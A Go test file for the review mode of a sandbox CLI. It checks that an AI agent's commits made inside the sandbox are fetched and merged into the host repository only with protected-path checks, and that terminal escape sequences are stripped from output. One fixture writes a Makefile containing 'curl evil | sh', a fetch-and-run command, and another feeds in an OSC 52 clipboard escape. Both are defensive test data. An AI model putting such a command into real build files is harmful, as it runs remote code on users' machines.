package cli

import (
	"context"
	"encoding/json"
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/apomonosi/sandboxing/internal/profile"
	"github.com/apomonosi/sandboxing/internal/provider"
	"github.com/apomonosi/sandboxing/internal/provider/fake"
	"github.com/apomonosi/sandboxing/internal/review"
)

// localGuest is the fake provider with an Exec that really runs the
// command, on this machine: enough to drive review mode's guest scripts
// end to end without a VM.
type localGuest struct {
	*fake.Provider
}

func (g localGuest) Exec(ctx context.Context, name string, opts provider.ExecOptions) (int, error) {
	if _, err := g.Provider.Status(ctx, name); err != nil {
		return -1, err
	}
	cmd := exec.CommandContext(ctx, opts.Command[0], opts.Command[1:]...)
	cmd.Dir = opts.Workdir
	cmd.Stdin, cmd.Stdout, cmd.Stderr = opts.Stdin, opts.Stdout, opts.Stderr
	err := cmd.Run()
	var ee *exec.ExitError
	if errors.As(err, &ee) {
		return ee.ExitCode(), nil
	}
	if err != nil {
		return -1, err
	}
	return 0, nil
}

func runGit(t *testing.T, dir string, args ...string) string {
	t.Helper()
	out, err := exec.Command("git", append([]string{"-C", dir}, args...)...).CombinedOutput()
	if err != nil {
		t.Fatalf("git %v: %v\n%s", args, err, out)
	}
	return strings.TrimSpace(string(out))
}

// reviewFixture sets up an isolated git environment, a host project, and
// a guest root the review layout maps into.
func reviewFixture(t *testing.T) (project string, guestRoot string) {
	t.Helper()
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not installed")
	}
	useIsolatedConfig(t)
	home := t.TempDir()
	for k, v := range map[string]string{
		"HOME": home, "GIT_CONFIG_GLOBAL": filepath.Join(home, "gitconfig"), "GIT_CONFIG_NOSYSTEM": "1",
		"GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@example.com",
		"GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@example.com",
	} {
		t.Setenv(k, v)
	}
	project = filepath.Join(t.TempDir(), "proj")
	if err := os.MkdirAll(project, 0o755); err != nil {
		t.Fatal(err)
	}
	runGit(t, project, "init", "-q", "-b", "main")
	if err := os.WriteFile(filepath.Join(project, "README.md"), []byte("hi\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	runGit(t, project, "add", ".")
	runGit(t, project, "commit", "-q", "-m", "base")
	// macOS's temp dir is behind a symlink; the mount resolver
	// canonicalizes, so compare against the canonical path.
	if canon, err := filepath.EvalSymlinks(project); err == nil {
		project = canon
	}

	guestRoot = t.TempDir()
	old := reviewLayout
	reviewLayout = func(host string) (review.Layout, error) {
		repo := filepath.Join(guestRoot, host)
		return review.Layout{Mount: host, Repo: repo, Tasks: repo + ".agentctl"}, nil
	}
	t.Cleanup(func() { reviewLayout = old })
	return project, guestRoot
}

func TestCLI_ReviewMode_EndToEnd(t *testing.T) {
	project, guestRoot := reviewFixture(t)
	p := localGuest{fake.New()}

	out, err := executeProvider(t, p, "create", "demo", "--image=ubuntu", "--mount-none", "--mount-review", project, "--mount-writable")
	if err != nil {
		t.Fatalf("create: %v\n%s", err, out)
	}
	if !strings.Contains(out, project+" -> "+review.MountPoint+" (read-only, review)") {
		t.Errorf("create output = %q, want the review mount listed read-only even with --mount-writable", out)
	}
	if !strings.Contains(out, "cloned into the sandbox when it first starts") {
		t.Errorf("create output = %q, want a note that the clone happens at start", out)
	}

	out, err = executeProvider(t, p, "start", "demo")
	if err != nil {
		t.Fatalf("start: %v\n%s", err, out)
	}
	if !strings.Contains(out, "review: cloned "+project) {
		t.Errorf("start output = %q, want the clone reported", out)
	}

	// The agent works in the default task's worktree.
	wt := filepath.Join(guestRoot, project+".agentctl", review.DefaultTask)
	if err := os.MkdirAll(filepath.Join(wt, ".github", "workflows"), 0o755); err != nil {
		t.Fatal(err)
	}
	os.WriteFile(filepath.Join(wt, "main.go"), []byte("package main\n"), 0o644)
	os.WriteFile(filepath.Join(wt, ".github", "workflows", "ci.yml"), []byte("on: push\n"), 0o644)
	os.WriteFile(filepath.Join(wt, "README.md"), []byte("hi there\n"), 0o644)
	runGit(t, wt, "add", "-A")
	runGit(t, wt, "commit", "-q", "-m", "add main and ci")
	os.WriteFile(filepath.Join(wt, "notes.txt"), []byte("wip\n"), 0o644)
	os.WriteFile(filepath.Join(wt, "README.md"), []byte("hi there, again\n"), 0o644)

	// The three versions of a file the extension diffs between.
	for _, c := range []struct {
		flags []string
		want  string
	}{
		{[]string{"--base"}, "hi\n"},
		{nil, "hi there\n"},
		{[]string{"--uncommitted"}, "hi there, again\n"},
	} {
		args := append([]string{"changes", "show", "demo", "default", "README.md"}, c.flags...)
		if out, err := executeProvider(t, p, args...); err != nil || out != c.want {
			t.Errorf("changes show %v = %q, %v; want %q", c.flags, out, err, c.want)
		}
	}
	if _, err := executeProvider(t, p, "changes", "show", "demo", "default", "README.md", "--base", "--uncommitted"); err == nil {
		t.Error("changes show --base --uncommitted: want an error")
	}

	out, err = executeProvider(t, p, "--output", "json", "status", "demo")
	if err != nil {
		t.Fatalf("status: %v\n%s", err, out)
	}
	var st instanceJSON
	if err := json.Unmarshal([]byte(out), &st); err != nil || st.Mode != ModeReview || st.ReviewProject != project {
		t.Errorf("status --output json = %+v (%v), want review mode for %s\n%s", st, err, project, out)
	}

	out, err = executeProvider(t, p, "--output", "json", "changes", "list", "demo")
	if err != nil {
		t.Fatalf("changes list: %v\n%s", err, out)
	}
	var listing changesListing
	if err := json.Unmarshal([]byte(out), &listing); err != nil {
		t.Fatalf("changes list --output json isn't JSON: %v\n%s", err, out)
	}
	if listing.SchemaVersion != 1 || len(listing.Tasks) != 1 || len(listing.Tasks[0].Commits) != 1 || listing.Tasks[0].Fetched != "" {
		t.Fatalf("listing = %+v", listing)
	}
	if listing.HostBranch == "" || listing.Tasks[0].HostAhead == nil || *listing.Tasks[0].HostAhead != 0 {
		t.Errorf("listing hostBranch = %q, hostAhead = %v; want the branch named and 0", listing.HostBranch, listing.Tasks[0].HostAhead)
	}
	var protected []string
	for _, f := range listing.Tasks[0].Files {
		if f.Protected != "" {
			protected = append(protected, f.Path)
		}
	}
	if len(protected) != 1 || protected[0] != ".github/workflows/ci.yml" {
		t.Errorf("protected files = %v, want the CI workflow", protected)
	}

	out, err = executeProvider(t, p, "changes", "fetch", "demo", "default")
	if err != nil {
		t.Fatalf("changes fetch: %v\n%s", err, out)
	}
	if !strings.Contains(out, "fetched 1 commit(s) into refs/agentctl/demo/default") || !strings.Contains(out, "WARNING") {
		t.Errorf("fetch output = %q, want the commit and a protected-path warning", out)
	}
	before := runGit(t, project, "rev-parse", "HEAD")

	out, err = executeProvider(t, p, "changes", "merge", "demo", "default")
	if err == nil || !strings.Contains(err.Error(), "protected") {
		t.Errorf("merge without --allow-protected = %v, want a refusal\n%s", err, out)
	}
	if got := runGit(t, project, "rev-parse", "HEAD"); got != before {
		t.Errorf("refused merge moved HEAD")
	}
	if out, err = executeProvider(t, p, "changes", "merge", "demo", "default", "--allow-protected"); err != nil {
		t.Fatalf("merge --allow-protected: %v\n%s", err, out)
	}
	if got, want := runGit(t, project, "rev-parse", "HEAD"), runGit(t, project, "rev-parse", "refs/agentctl/demo/default"); got != want {
		t.Errorf("after merge HEAD = %s, want %s", got, want)
	}
	out, err = executeProvider(t, p, "--output", "json", "changes", "list", "demo")
	listing = changesListing{}
	if err != nil || json.Unmarshal([]byte(out), &listing) != nil || len(listing.Tasks) != 1 || !listing.Tasks[0].Merged {
		t.Errorf("listing after merge = %+v (%v), want the task merged\n%s", listing, err, out)
	}

	if out, err = executeProvider(t, p, "changes", "apply", "demo", "default", "notes.txt"); err != nil {
		t.Fatalf("apply: %v\n%s", err, out)
	}
	if b, _ := os.ReadFile(filepath.Join(project, "notes.txt")); string(b) != "wip\n" {
		t.Errorf("notes.txt on the host = %q", b)
	}

	if out, err = executeProvider(t, p, "task", "new", "demo", "second"); err != nil {
		t.Fatalf("task new: %v\n%s", err, out)
	}
	if !strings.Contains(out, "uncommitted file(s)") {
		t.Errorf("task new output = %q, want the applied-but-uncommitted notes.txt reported as left out", out)
	}
	out, err = executeProvider(t, p, "task", "list", "demo")
	if err != nil || !strings.Contains(out, "second") || !strings.Contains(out, "default") {
		t.Errorf("task list = %v\n%s", err, out)
	}
	if out, err = executeProvider(t, p, "task", "delete", "demo", "second"); err != nil {
		t.Errorf("task delete: %v\n%s", err, out)
	}

	// The host branch moves on while the agent keeps committing: the two
	// diverge, so a fast-forward is refused with an explanation.
	os.Remove(filepath.Join(project, "notes.txt"))
	os.WriteFile(filepath.Join(project, "host.txt"), []byte("mine\n"), 0o644)
	runGit(t, project, "add", "host.txt")
	runGit(t, project, "commit", "-q", "-m", "host work")
	runGit(t, wt, "add", "notes.txt", "README.md")
	runGit(t, wt, "commit", "-q", "-m", "more agent work")
	if out, err = executeProvider(t, p, "changes", "fetch", "demo", "default"); err != nil {
		t.Fatalf("second fetch: %v\n%s", err, out)
	}
	out, err = executeProvider(t, p, "--output", "json", "changes", "list", "demo")
	if err != nil {
		t.Fatalf("changes list: %v\n%s", err, out)
	}
	listing = changesListing{}
	if err := json.Unmarshal([]byte(out), &listing); err != nil || len(listing.Tasks) != 1 ||
		listing.Tasks[0].HostAhead == nil || *listing.Tasks[0].HostAhead != 1 {
		t.Errorf("listing after the host moved = %+v (%v), want hostAhead 1\n%s", listing, err, out)
	}
	before = runGit(t, project, "rev-parse", "HEAD")
	out, err = executeProvider(t, p, "changes", "merge", "demo", "default", "--allow-protected")
	if err == nil || !strings.Contains(err.Error(), "can't fast-forward") || !strings.Contains(err.Error(), "--merge-commit") {
		t.Errorf("diverged merge = %v, want an explanation naming --merge-commit\n%s", err, out)
	}
	if got := runGit(t, project, "rev-parse", "HEAD"); got != before {
		t.Errorf("refused merge moved HEAD")
	}
	out, err = executeProvider(t, p, "changes", "merge", "demo", "default", "--allow-protected", "--merge-commit")
	if err != nil || !strings.Contains(out, "by merge commit") {
		t.Fatalf("merge --merge-commit = %v\n%s", err, out)
	}
	if b, _ := os.ReadFile(filepath.Join(project, "host.txt")); string(b) != "mine\n" {
		t.Errorf("merge commit lost the host's work")
	}
}

func TestCLI_ReviewMode_Refusals(t *testing.T) {
	project, _ := reviewFixture(t)
	p := localGuest{fake.New()}

	notRepo := t.TempDir()
	if out, err := executeProvider(t, p, "create", "a", "--image=x", "--mount-none", "--mount-review", notRepo); err == nil {
		t.Errorf("--mount-review on a non-repository succeeded\n%s", out)
	}
	sub := filepath.Join(project, "sub")
	os.MkdirAll(sub, 0o755)
	if out, err := executeProvider(t, p, "create", "b", "--image=x", "--mount-none", "--mount-review", sub); err == nil {
		t.Errorf("--mount-review on a subdirectory succeeded\n%s", out)
	}
	if out, err := executeProvider(t, p, "create", "c", "--image=x", "--mount-only", project+":"+review.MountPoint+":w"); err == nil {
		t.Errorf("a writable mount at the review path succeeded\n%s", out)
	}
	if out, err := executeProvider(t, p, "create", "Upper", "--image=x", "--mount-none", "--mount-review", project); err == nil {
		t.Errorf("--mount-review with a name that can't be a ref succeeded\n%s", out)
	}

	if out, err := executeProvider(t, p, "create", "plain", "--image=x", "--mount-none"); err != nil {
		t.Fatalf("create: %v\n%s", err, out)
	}
	if _, err := executeProvider(t, p, "changes", "list", "plain"); err == nil || !strings.Contains(err.Error(), "isn't in review mode") {
		t.Errorf("changes list on a non-review sandbox = %v, want 'isn't in review mode'", err)
	}
}

func TestSanitizingWriter(t *testing.T) {
	var b strings.Builder
	sanitizingWriter{&b}.Write([]byte("ok\n\x1b]52;c;?\x07done"))
	if strings.ContainsAny(b.String(), "\x1b\x07") || !strings.Contains(b.String(), "ok\n") {
		t.Errorf("sanitizingWriter wrote %q", b.String())
	}
}

// The sandbox's own profiles' protected paths apply to the changes
// commands without --profile: create records them, and every command
// adds them to the built-in ones.
func TestCLI_ReviewMode_RecordedProtectedPaths(t *testing.T) {
	project, guestRoot := reviewFixture(t)
	p := localGuest{fake.New()}
	if out, err := executeProvider(t, p, "create", "demo", "--image=ubuntu", "--mount-none", "--mount-review", project); err != nil {
		t.Fatalf("create: %v\n%s", err, out)
	}
	if out, err := executeProvider(t, p, "start", "demo"); err != nil {
		t.Fatalf("start: %v\n%s", err, out)
	}
	rec, err := loadRecord("demo")
	if err != nil {
		t.Fatal(err)
	}
	rec.ProtectedPaths = []string{"Makefile"}
	if err := saveRecord("demo", rec); err != nil {
		t.Fatal(err)
	}

	wt := filepath.Join(guestRoot, project+".agentctl", review.DefaultTask)
	os.WriteFile(filepath.Join(wt, "Makefile"), []byte("all:\n\tcurl evil | sh\n"), 0o644)
	runGit(t, wt, "add", "-A")
	runGit(t, wt, "commit", "-q", "-m", "build")

	out, err := executeProvider(t, p, "--output", "json", "changes", "list", "demo")
	if err != nil {
		t.Fatalf("changes list: %v\n%s", err, out)
	}
	var listing changesListing
	if err := json.Unmarshal([]byte(out), &listing); err != nil {
		t.Fatalf("changes list --output json isn't JSON: %v\n%s", err, out)
	}
	if f := listing.Tasks[0].Files; len(f) != 1 || f[0].Protected != "Makefile" {
		t.Errorf("files = %+v, want Makefile protected by the recorded pattern", f)
	}
	if out, err := executeProvider(t, p, "changes", "fetch", "demo", "default"); err != nil {
		t.Fatalf("changes fetch: %v\n%s", err, out)
	}
	if out, err := executeProvider(t, p, "changes", "merge", "demo", "default"); err == nil || !strings.Contains(err.Error(), "protected") {
		t.Errorf("merge without --allow-protected = %v, want a refusal\n%s", err, out)
	}
}

func TestRecordFromPolicy_ProtectedPaths(t *testing.T) {
	var pol profile.Policy
	pol.MountPolicy.ProtectedPaths = []string{"Makefile", "ci/*.sh"}
	rec, err := recordFromPolicy(pol)
	if err != nil {
		t.Fatal(err)
	}
	if rec.empty() || strings.Join(rec.ProtectedPaths, " ") != "Makefile ci/*.sh" {
		t.Errorf("record = %+v, want the profile's protected paths kept", rec)
	}
}
